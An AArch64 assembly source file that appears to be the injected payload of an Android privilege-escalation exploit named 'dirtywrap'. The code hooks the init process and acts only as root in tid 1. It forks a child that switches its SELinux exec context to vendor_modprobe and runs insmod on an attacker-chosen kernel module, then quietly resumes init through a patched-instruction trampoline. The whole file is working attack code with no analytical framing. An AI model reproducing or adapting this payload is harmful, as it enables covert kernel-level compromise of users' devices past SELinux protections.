/* Clean-room init-hook payload. Code and fixed data share one read-only
 * alloc section and are addressed only with PC-relative labels so the whole
 * payload_start..payload_end block can be copied and patched as a unit. */

    .equ SYS_MKNODAT, 33
    .equ SYS_OPENAT, 56
    .equ SYS_CLOSE, 57
    .equ SYS_WRITE, 64
    .equ SYS_EXIT_GROUP, 94
    .equ SYS_GETUID, 174
    .equ SYS_GETTID, 178
    .equ SYS_CLONE, 220
    .equ SYS_EXECVE, 221

    .equ AT_FDCWD, -100
    .equ SIGCHLD, 17
    .equ O_WRONLY, 1
    .equ O_CLOEXEC, 0x80000
    .equ SELINUX_CONTEXT_LENGTH, 22

    .equ MUTEX_PATH_CAPACITY, 512
    .equ KO_TARGET_PATH_CAPACITY, 512

    .section .dirtywrap_init_hook,"ax",@progbits
    .p2align 2

    .global dirtywrap_init_payload_start
    .global dirtywrap_init_entry
dirtywrap_init_payload_start:
dirtywrap_init_entry:
    /* Save x0-x30 plus NZCV; the 0x100-byte frame keeps sp 16-byte aligned. */
    sub sp, sp, #0x100
    stp x0, x1, [sp, #0x00]
    stp x2, x3, [sp, #0x10]
    stp x4, x5, [sp, #0x20]
    stp x6, x7, [sp, #0x30]
    stp x8, x9, [sp, #0x40]
    stp x10, x11, [sp, #0x50]
    stp x12, x13, [sp, #0x60]
    stp x14, x15, [sp, #0x70]
    stp x16, x17, [sp, #0x80]
    stp x18, x19, [sp, #0x90]
    stp x20, x21, [sp, #0xa0]
    stp x22, x23, [sp, #0xb0]
    stp x24, x25, [sp, #0xc0]
    stp x26, x27, [sp, #0xd0]
    stp x28, x29, [sp, #0xe0]
    str x30, [sp, #0xf0]
    mrs x0, nzcv
    str x0, [sp, #0xf8]

    /* Trigger only when running as root in init (tid 1). */
    mov x8, #SYS_GETUID
    svc #0
    cbnz x0, restore_return
    mov x8, #SYS_GETTID
    svc #0
    cmp x0, #1
    b.ne restore_return

    /* One-shot mutex: mknodat creates the regular file with O_EXCL semantics
     * without a file open check, which init lacks on this directory. */
    mov x0, #AT_FDCWD
    adr x1, dirtywrap_init_mutex_path
    mov x2, #0x8180                 /* S_IFREG | 0600 */
    mov x3, xzr
    mov x8, #SYS_MKNODAT
    svc #0
    cmp x0, #0
    b.lt restore_return

    /* clone(SIGCHLD, 0, 0, 0, 0): only the child loads the module. */
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_CLONE
    svc #0
    cbnz x0, restore_return

    /* Child path; every failure exits the child without resuming init. */
    mov x0, #AT_FDCWD
    adr x1, attr_exec_path
    mov x2, #O_WRONLY
    movk x2, #(O_CLOEXEC >> 16), lsl #16
    mov x3, xzr
    mov x8, #SYS_OPENAT
    svc #0
    cmp x0, #0
    b.lt child_fail
    mov x19, x0

    adr x20, selinux_context
    mov x21, #SELINUX_CONTEXT_LENGTH
child_write_loop:
    mov x0, x19
    mov x1, x20
    mov x2, x21
    mov x8, #SYS_WRITE
    svc #0
    cmp x0, #0
    b.le child_fail
    cmp x0, x21
    b.gt child_fail
    add x20, x20, x0
    sub x21, x21, x0
    cbnz x21, child_write_loop

    mov x0, x19
    mov x8, #SYS_CLOSE
    svc #0
    cmp x0, #0
    b.lt child_fail

    /* execve(insmod, {insmod, ko_target, NULL}, {NULL}) */
    sub sp, sp, #32
    adr x0, insmod_path
    adr x1, dirtywrap_init_ko_target_path
    str x0, [sp, #0]
    str x1, [sp, #8]
    stp xzr, xzr, [sp, #16]
    mov x1, sp
    add x2, sp, #24
    mov x8, #SYS_EXECVE
    svc #0

child_fail:
    mov x0, #1
    mov x8, #SYS_EXIT_GROUP
    svc #0
    b child_fail

restore_return:
    ldr x0, [sp, #0xf8]
    msr nzcv, x0
    ldp x0, x1, [sp, #0x00]
    ldp x2, x3, [sp, #0x10]
    ldp x4, x5, [sp, #0x20]
    ldp x6, x7, [sp, #0x30]
    ldp x8, x9, [sp, #0x40]
    ldp x10, x11, [sp, #0x50]
    ldp x12, x13, [sp, #0x60]
    ldp x14, x15, [sp, #0x70]
    ldp x16, x17, [sp, #0x80]
    ldp x18, x19, [sp, #0x90]
    ldp x20, x21, [sp, #0xa0]
    ldp x22, x23, [sp, #0xb0]
    ldp x24, x25, [sp, #0xc0]
    ldp x26, x27, [sp, #0xd0]
    ldp x28, x29, [sp, #0xe0]
    ldr x30, [sp, #0xf0]
    add sp, sp, #0x100
    b dirtywrap_init_relocated_instruction

    .p2align 2
attr_exec_path:
    .asciz "/proc/self/attr/exec"
selinux_context:
    .asciz "u:r:vendor_modprobe:s0"
insmod_path:
    .asciz "/vendor/bin/insmod"

    .p2align 3
    .global dirtywrap_init_mutex_path
dirtywrap_init_mutex_path:
    .zero MUTEX_PATH_CAPACITY

    .global dirtywrap_init_ko_target_path
dirtywrap_init_ko_target_path:
    .zero KO_TARGET_PATH_CAPACITY

    .p2align 2
    .global dirtywrap_init_relocated_instruction
dirtywrap_init_relocated_instruction:
    .word 0xd503201f                /* NOP slot; backend writes relocated insn */
    .global dirtywrap_init_return_branch
dirtywrap_init_return_branch:
    .word 0xd503201f                /* NOP slot; backend writes branch to hook+4 */

    .global dirtywrap_init_payload_end
dirtywrap_init_payload_end:

    .section .note.GNU-stack,"",@progbits
